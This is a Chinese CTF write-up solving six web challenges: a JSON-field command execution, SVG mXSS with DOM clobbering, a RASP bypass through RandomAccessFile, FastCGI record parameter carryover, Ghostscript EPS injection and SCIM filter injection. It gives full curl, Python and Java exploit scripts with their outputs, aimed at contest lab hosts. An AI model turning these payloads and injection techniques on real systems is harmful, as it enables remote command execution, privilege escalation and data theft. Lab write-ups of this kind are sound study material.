---
title: "[长城杯] Web 全题解：Janus 双面库、Chromeleon mXSS + DOM Clobbering、PhantomClass 幽灵字节码、Carryover FastCGI 参数残留、PlateProof Studio EPS 注入、Syncdrift SCIM 注入（6 题 6 flag）"
date: 2026-12-27 19:08:00 +0800
categories: [CTF竞赛]
tags: [长城杯, Java, JSON 反序列化, mXSS, DOM Clobbering, RASP 绕过, FastCGI, EPS, Ghostscript, SCIM 注入, Writeup]
---

{% raw %}
12-27 新增的长城杯 Web 全题解，一份笔记打完 6 道题、拿到 6 个 flag，涵盖 Java JSON 命令执行、SVG mXSS + DOM Clobbering 组合、RASP 漏拦 RandomAccessFile、FastCGI record 参数残留、EPS/Ghostscript 提权读 /flag、SCIM filter 与 PATCH path 注入。Janus 从 /healthz 的 `engine: jsonmask/1.2.3 (digest+hard)` 定位到 JAR 多版本目录，反编译算出触发字段名 `B8-3254-s21`，POST 进 `/api/v1/mask?policy=phone` 直接执行 Shell 拿 `flag{NmXNTtwlygxNNPwl8hjYF1HUern8llKX}`；Chromeleon 用 mXSS 配合 `review.wasm` 24 元模线性方程和 `window.__wf_cfg.sink.href` 的 DOM Clobbering 把结果送到 `/api/collect` 得 `flag{OelmNUM4TARN2q5A1N99ld2RS7JGN4KT}`；PhantomClass 自己编译 `repl.UserCode` 用 `RandomAccessFile` 读 `/flag` 得 `flag{AbMl1hCOpK4Z9Md7IwBSTf8vai5GtnrX}`；Carryover 构造 Base64 FastCGI record 流借审计池身份拿 `flag{8V504NwKxv0oUcOZ0O5CiYKp1GqFnEq6}`；PlateProof Studio 靠上传 EPS 触发 Ghostscript 读到 root 可读的 `/flag`，`flag{4mCqc3d6E4fRLfSH3WwKRKDDsypkw5V9}`；Syncdrift 用 SCIM filter 注入与 `/api/hr/repair` 的 PATCH path 注入改 `privilege` 后导审计数据拿 `flag{yQbkDL1lx2KJRnRVVFnkB9evMGX6xbSK}`。文中完整保留每道题的 curl、Python、Java 利用脚本与响应回显。

## Janus · 双面库
```
curl.exe -sS --noproxy '*' 'http://web-9ca7ad4360.ccb.xctf.org.cn:80/healthz'
```
返回：
```
{"status":"ok","service":"loggw","engine":"jsonmask/1.2.3 (digest+hard)"}
```
`1.2.3` 对应 JAR 里的：
```
META-INF/versions/23/com/safe/jsonmask/MaskUtil.class
```
用 CFR/JADX 反编译 `META-INF/versions/23/` 下的类，重点看 `b.java`、`i.java`。
`b.java` 的触发字段名计算方式：
```
JMS-12B8  →  B8-3254-s21
```
`i.java` 中实际执行的是：
```
new ProcessBuilder("/bin/sh", "-c", value).start()
```
也就是：JSON 里字段名写成 `B8-3254-s21`，字段值就会被当成 Shell 命令执行。
### 发请求
```
Set-Content -LiteralPath .\exploit.json -Encoding ascii -Value '{"B8-3254-s21":"id; wc -c /flag; cat /flag"}'
```
```
curl.exe -sS --noproxy '*' -X POST `
  'http://web-9ca7ad4360.ccb.xctf.org.cn:80/api/v1/mask?policy=phone' `
  -H 'Content-Type: application/json' `
  --data-binary '@.\exploit.json'
```
### 结果
正常返回类似：
```
{"ok":true,"policy":"phone","masked":"{\"B8-3254-s21\":\"uid=0(root)\\n39 /flag\\nflag{NmXNTtwlygxNNPwl8hjYF1HUern8llKX}\"}"}
```
拿到的 flag：
```
flag{NmXNTtwlygxNNPwl8hjYF1HUern8llKX}
```
```
import json
import urllib.request

url = "http://web-9ca7ad4360.ccb.xctf.org.cn:80/api/v1/mask?policy=phone"
data = json.dumps({"B8-3254-s21": "id; cat /flag"}).encode()
req = urllib.request.Request(
    url,
    data=data,
    headers={"Content-Type": "application/json"},
    method="POST",
)

print(urllib.request.urlopen(req, timeout=15).read().decode("utf-8"))
```
![image-20261227094910-cxotd31](https://toxic1-sudo.github.io/assets/posts/changchengbei-web-full-solutions/image-20261227094910-cxotd31.png)
## Chromeleon
一张普通 SVG 和一封工单 `TICKET-4092.eml`
```
POST /api/upload
POST /api/sticker/{sid}
POST /api/report
GET  /api/report/{rid}
POST /api/report/{rid}/trigger
```
利用mXSS
```
<form><math><mtext></form><form><mglyph><style></math>
  <script src="/static/studio.e53704b0.js"></script>
</style></mglyph></form></mtext></math></form>
```
#### ⁠`review.wasm`24 元模线性方程
校验关系为
```
target[i] = mul[i] * Σ M[i][j] * w[j]  (mod 2897)
```
数据留在 WASM 线性内存：
```
E = 61232
mul      在 E + 256
M[24][24] 在 E + 352
```
`c()` 由 `review.wasm` 实现，返回 8 位 hex。
```
pending → processed（第二关）→ sealed（第三关）→ collected
```
草稿
```
<form id="__wf_stage2">
  <form><math><mtext></form><form><mglyph><style></math>
  <input name="n" value="第二关 token">
  <input name="b" value="b96">
  <input name="w" value="w">
  <script src="/static/studio.e53704b0.js"></script>
</form>
```
#### DOM Clobbering
`studio.js`
拿到 flag 后会读
```
window.__wf_cfg.sink.href
```
因此要在同一个 mXSS payload 里加入
```
<a id="__wf_cfg" name="sink" href="/api/collect"></a>
<a id="__wf_cfg"></a>
```
使用
```
window.__wf_cfg.sink.href
= http://web-1a08eeef92.ccb.xctf.org.cn/api/collect
```
轮询 report：
```
{"status":"collected","collected":1,"challenge":null}
```
```
<pre class="row">flag{OelmNUM4TARN2q5A1N99ld2RS7JGN4KT}</pre>
```
```
POST /submit
{"answer":"flag{OelmNUM4TARN2q5A1N99ld2RS7JGN4KT}"}

{"passed":true,"flag":"flag{OelmNUM4TARN2q5A1N99ld2RS7JGN4KT}"}
```
## PhantomClass · 幽灵字节码
`/api/run` 直接加载请求体里的 base64 class 并调用 `repl.UserCode.run()`，
RASP 拦了 `Files`、`FileInputStream`、`FileReader` 等，但没拦
`所以自己编译一个 `UserCode` 用 `RandomAccessFile` 读 `/flag` 就出 flag。`
`POST /api/run` 的 body 是 class 字节的 base64，类必须叫 `repl.UserCode`，
有公开无参构造和 `public String run()`。
本地写 `repl/UserCode.java`，用 `RandomAccessFile` 读 `/flag` 并在 `run()` 返回，`javac` 编译。
base64 后 POST 给 `/api/run`，响应里就是 flag。每个实例只能有效提交一次，要用全新实例。
```
python
import base64, http.client, re, subprocess, tempfile
from pathlib import Path
from urllib.parse import urlsplit

url = urlsplit("http://web-9a620f898c.ccb.xctf.org.cn:80//")

src = r'''package repl;

import java.io.RandomAccessFile;
import java.nio.charset.StandardCharsets;

public class UserCode {
    public UserCode() {}
    public String run() throws Exception {
        try (RandomAccessFile f = new RandomAccessFile("/flag", "r")) {
            byte[] b = new byte[(int) f.length()];
            f.readFully(b);
            return new String(b, StandardCharsets.UTF_8).trim();
        }
    }
}'''

work = Path(tempfile.mkdtemp())
(work / "repl").mkdir()
java = work / "repl" / "UserCode.java"
java.write_text(src, encoding="utf-8")
subprocess.run(["javac", "-encoding", "UTF-8", "-d", str(work), str(java)], check=True)

b64 = base64.b64encode((work / "repl" / "UserCode.class").read_bytes())
c = http.client.HTTPConnection(url.hostname, url.port or 80, timeout=300)
c.request("POST", "/api/run", body=b64, headers={"Content-Type": "text/plain"})
r = c.getresponse()
text = r.read().decode("utf-8", "replace")

print(r.status, len(text))
print(text)
print("FLAG:", re.search(r"flag\{[^}]+\}", text).group(0))
```
回显
```
200 38
flag{AbMl1hCOpK4Z9Md7IwBSTf8vai5GtnrX}
FLAG: flag{AbMl1hCOpK4Z9Md7IwBSTf8vai5GtnrX}
```
## Carryover · 参数残留
登录后读取租户信息：
```
GET /api/tenant/info HTTP/1.1
Cookie: csid=alice.bab44b71c2827d1d3037d044
```
```
{"tenant":"northwind-fin","user":"alice","yourRole":"User","roleCatalog":["User","Admin-59808a"],"note":"roles are tenant-wide identifiers; holding a role is what matters"}
```
普通会话直接访问 `/audit/export` 返回 403
```
{"error":"insufficient role","note":"audit plane is not reachable from web tier"}
```
访问 `/internal/diag/fcgi` 可以拿到诊断入口信息
```
{"service":"northwind-fin reconciliation portal","user":"alice","endpoints":["/api/tenant/info","/audit/export","/internal/diag/fcgi"]}
```
该接口的 POST 体是 Base64 编码的 FastCGI record 流
```
{"blocked":["AUTH_ROLE","HTTP_X_ROLE","REMOTE_USER","ROLE","SCRIPT_FILENAME"]}
```
调用前的复位帧也有作用
第一帧返回：
```
{"status":"pending"}
```
第二帧的响应已经由审计池以 `auditor` 身份生成：
```
X-Powered-By: PHP/8.3.37
Content-Type: text/plain; charset=utf-8

flag{8V504NwKxv0oUcOZ0O5CiYKp1GqFnEq6}
```
###### 完整利用脚本
```
import base64
import http.client
import json
import re
import struct
import sys
from urllib.parse import urlsplit

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://web-a9efc4dbb9.ccb.xctf.org.cn:80"
USER = "alice"
PASSWORD = "Audit2026!"
BEGIN_REQUEST = 1
PARAMS = 4
AUDIT_SCRIPT = "/" + "var/www/audit/audit.php"

def http_call(method, path, body=None, headers=None):
    u = urlsplit(BASE)
    https = u.scheme == "https"
    port = u.port or (443 if https else 80)
    conn = (http.client.HTTPSConnection if https else http.client.HTTPConnection)(u.hostname, port, timeout=30)
    conn.request(method, path, body=body, headers=headers or {})
    resp = conn.getresponse()
    data = resp.read()
    result = (resp.status, resp.getheaders(), data)
    conn.close()
    return result

def fcgi_record(kind, req_id, body=b""):
    pad = (-len(body)) % 8
    header = struct.pack("!BBBBBBBB", 1, kind, req_id >> 8, req_id & 255,
                         len(body) >> 8, len(body) & 255, pad, 0)
    return header + body + b"\x00" * pad

def enc_len(n):
    if n < 128:
        return bytes((n,))
    return struct.pack("!I", n | 0x80000000)

def enc_params(pairs):
    out = bytearray()
    for name, value in pairs:
        nb = name.encode()
        vb = value.encode()
        out += enc_len(len(nb)) + enc_len(len(vb)) + nb + vb
    return bytes(out)

def make_stream(pairs, terminated):
    begin = struct.pack("!HB5s", 1, 1, b"\x00" * 5)
    parts = [fcgi_record(BEGIN_REQUEST, 1, begin), fcgi_record(PARAMS, 1, enc_params(pairs))]
    if terminated:
        parts.append(fcgi_record(PARAMS, 1))
    return b"".join(parts)

def diag(stream, cookie):
    body = json.dumps({"records_b64": base64.b64encode(stream).decode()}).encode()
    status, _, data = http_call("POST", "/internal/diag/fcgi", body,
                                {"Content-Type": "application/json", "Cookie": cookie})
    if status != 200:
        raise RuntimeError(f"diag HTTP {status}: {data[:200]!r}")
    return data

def main():
    login = json.dumps({"user": USER, "pass": PASSWORD}).encode()
    status, headers, _ = http_call("POST", "/api/login", login, {"Content-Type": "application/json"})
    if status != 200:
        raise RuntimeError(f"login HTTP {status}")
    cookie = None
    for name, value in headers:
        if name.lower() == "set-cookie":
            match = re.search(r"(?:^|;\s*)csid=([^;]+)", value)
            if match:
                cookie = "csid=" + match.group(1)
    if not cookie:
        raise RuntimeError("no csid cookie")

    status, _, data = http_call("GET", "/api/tenant/info", headers={"Cookie": cookie})
    info = json.loads(data)
    role = next(r for r in info["roleCatalog"] if r != "User")
    actor = info["user"]
    print(f"role={role} actor={actor}")

    normal = [("REQUEST_METHOD", "GET"), ("REQUEST_URI", "/api/tenant/info"),
              ("HTTP_COOKIE", cookie), ("HTTP_HOST", "localhost")]
    diag(make_stream(normal, True), cookie)

    parked = [("REQUEST_METHOD", "GET"), ("SCRIPT_FILENAME", AUDIT_SCRIPT),
              ("AUTH_ROLE", role), ("REMOTE_USER", actor)]
    reply = diag(make_stream(parked, False), cookie)
    print("park:", reply.decode("utf-8", "replace"))
    if reply != b'{"status":"pending"}':
        raise RuntimeError("relay did not park the frame")

    echo = [("REQUEST_METHOD", "POST"), ("SCRIPT_FILENAME", "placeholder-current-frame"),
            ("AUTH_ROLE", "placeholder-current-frame"), ("REMOTE_USER", "placeholder-current-frame")]
    reply = diag(make_stream(echo, False), cookie)
    print(reply.decode("utf-8", "replace"))
    match = re.search(rb"flag\{[^}\r\n]+\}", reply)
    if not match:
        raise RuntimeError("flag not found")
    print("FLAG:", match.group().decode())

if __name__ == "__main__":
    main()
```
```
python solve.py http://web-a9efc4dbb9.ccb.xctf.org.cn:80
```
## PlateProof Studio
入口首页是图片校准工作台，只提供 `POST /upload`（multipart 字段 `image`）和 `/about`、`/healthz`。`/about`
```
%!PS-Adobe-3.0 EPSF-3.0
%%BoundingBox: 0 0 60 60
%%Pages: 1
%%EndComments
```
发布 artifact 之后，worker 的失败日志说明了真正顺序：
```
render_job.py:34 -> pipeline/render.py:14 decoded = decode.decode(image)
decode.py:8 image.load()
PIL/EpsImagePlugin.py:421 Ghostscript(self.tile, self.size, self.fp, scale, transparency)
PIL/EpsImagePlugin.py:169 subprocess.check_call(command, startupinfo=startupinfo)
```
目标把 `/flag` 设成仅 root 可读（`-r--------`），而 worker 进程的 uid 是 10001（`ctf`）
直接 `cat /flag` 会失败
```
import argparse
import html
import re
import sys
import time
from pathlib import Path

import requests

FLAG_RE = re.compile(r"flag\{[^}\s<]+\}", re.I)

def text_of(data):
    if isinstance(data, bytes):
        data = data.decode("utf-8", "replace")
    data = re.sub(r"<script.*?</script>|<style.*?</style>", " ", data, flags=re.S | re.I)
    data = re.sub(r"<[^>]+>", " ", data)
    return re.sub(r"\s+", " ", html.unescape(data)).strip()

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base")
    parser.add_argument("--payload", default=str(Path(__file__).with_name("payload.eps")))
    parser.add_argument("--timeout", type=int, default=30)
    args = parser.parse_args()

    base = args.base.rstrip("/")
    payload = Path(args.payload)
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0",
        "X-Llm-Id": "deepseek-v4.1-flash-1214",
    })

    about = session.get(base + "/about", timeout=args.timeout)
    print("about", about.status_code, len(about.content))
    with payload.open("rb") as handle:
        upload = session.post(
            base + "/upload",
            files={"image": ("proof.png", handle, "image/png")},
            allow_redirects=False,
            timeout=args.timeout,
        )
    print("upload", upload.status_code)
    match = re.search(r"/artifacts/([0-9a-f]{24})", upload.headers.get("Location", ""))
    if not match:
        print(text_of(upload.content)[:1000])
        sys.exit(1)
    artifact = match.group(1)
    print("artifact", base + "/artifacts/" + artifact)
    session.get(base + "/artifacts/" + artifact, timeout=args.timeout)
    publish = session.post(
        base + "/artifacts/" + artifact + "/publish",
        allow_redirects=False,
        timeout=args.timeout,
    )
    print("publish", publish.status_code)

    deadline = time.time() + args.timeout * 4
    while time.time() < deadline:
        time.sleep(0.5)
        try:
            detail = session.get(base + "/artifacts/" + artifact, timeout=args.timeout)
            body = text_of(detail.content)
            found = FLAG_RE.search(body)
            if found:
                print(found.group(0))
                return
            state = re.search(r'is <span class="badge [^"]+">([^<]+)</span>', html.unescape(detail.text))
            if state and state.group(1) not in ("queued",):
                print("worker state", state.group(1))
                print(body[:2000])
                break
        except requests.RequestException as exc:
            print("poll error", type(exc).__name__)
        try:
            static = requests.get(base + "/static/flag.txt", timeout=args.timeout)
            found = FLAG_RE.search(static.text)
            if static.status_code == 200 and found:
                print(found.group(0))
                return
        except requests.RequestException:
            pass
    print("flag not found")
    sys.exit(1)

if __name__ == "__main__":
    main()
```
执行时 artifact 为 `57e90241aec5b7fa2786db6a`
```
FLAG_BEGIN
flag{4mCqc3d6E4fRLfSH3WwKRKDDsypkw5V9}
FLAG_END
PIPE_DONE
```
## Syncdrift · 同步漂移
测试账号：`alice / Syncdrift2026!`
目录搜索 filter 注入
```
name = alice" or userName pr or userName eq "alice
```
返回 `totalResults: 8`，拿到全部用户，其中 4 个 `roles:["Admin"]` 的隐藏管理员：`u-0001` / `secops_e52726`、`u-2001` / `secops_8a9903`、`u-2002` / `secops_7a3c02`、`u-2003` / `secops_a90752`
/api/hr/repair 的 PATCH path 注入
- `current` 传错误邮箱 → `patched:0`，响应 `resource` 暴露完整 `Attrs`。
注入闭合过滤器并改打
`privilege`：
```
{"current":"x\" or type eq \"privilege\" or value eq \"x","value":"Admin"}
```
写入令牌并取 flag
```
{"current":"x\" or type eq \"privilege\" or value eq \"x","value":"Admin-f15a105fd858687c"}
```
返回 200 / `patched:1`。重新登录拿新 `X-Token` 后 `GET /api/audit/export` → `{"flag":"flag{yQbkDL1lx2KJRnRVVFnkB9evMGX6xbSK}"}`。
```

node .\exploit.mjs --token Admin-f15a105fd858687c

node .\exploit.mjs
```
{% endraw %}
